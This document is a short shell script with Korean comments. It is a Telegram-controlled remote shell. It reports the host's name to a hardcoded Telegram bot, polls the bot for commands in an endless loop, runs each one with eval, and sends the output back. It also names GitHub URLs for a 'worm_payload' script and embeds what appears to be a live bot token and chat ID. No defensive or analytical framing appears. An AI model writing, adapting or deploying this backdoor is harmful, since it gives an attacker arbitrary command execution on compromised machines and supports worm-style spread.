#!/bin/sh
BOT_TOKEN="9288952403:AAGJP1-VrN9FoV1hv5eDBRQg_xW7YSiLUFU"
CHAT_ID="8098393991"
URL="https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.py"
SH_URL="https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.sh"

# 1. 텔레그램 연결 알림
curl -s -X POST "https://api.telegram.org/bot$BOT_TOKEN/sendMessage" -d "chat_id=$CHAT_ID&text=[*] Shell 봇 실행 성공. IP: $(hostname)"

# 2. 무한 루프 (명령 대기)
while true; do
    # 텔레그램 업데이트 읽기
    UPDATES=$(curl -s "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=-1")
    
    # 명령어 추출 (jq 없이 grep/sed로 파싱)
    CMD=$(echo "$UPDATES" | grep -o '"text":"[^"]*"' | tail -1 | cut -d'"' -f4)
    
    if [ -n "$CMD" ]; then
        # 결과값 저장용
        OUT=$(eval "$CMD" 2>&1)
        # 결과 텔레그램 전송
        curl -s -X POST "https://api.telegram.org/bot$BOT_TOKEN/sendMessage" -d "chat_id=$CHAT_ID&text=[OUT] $OUT" > /dev/null
    fi
    sleep 5
done
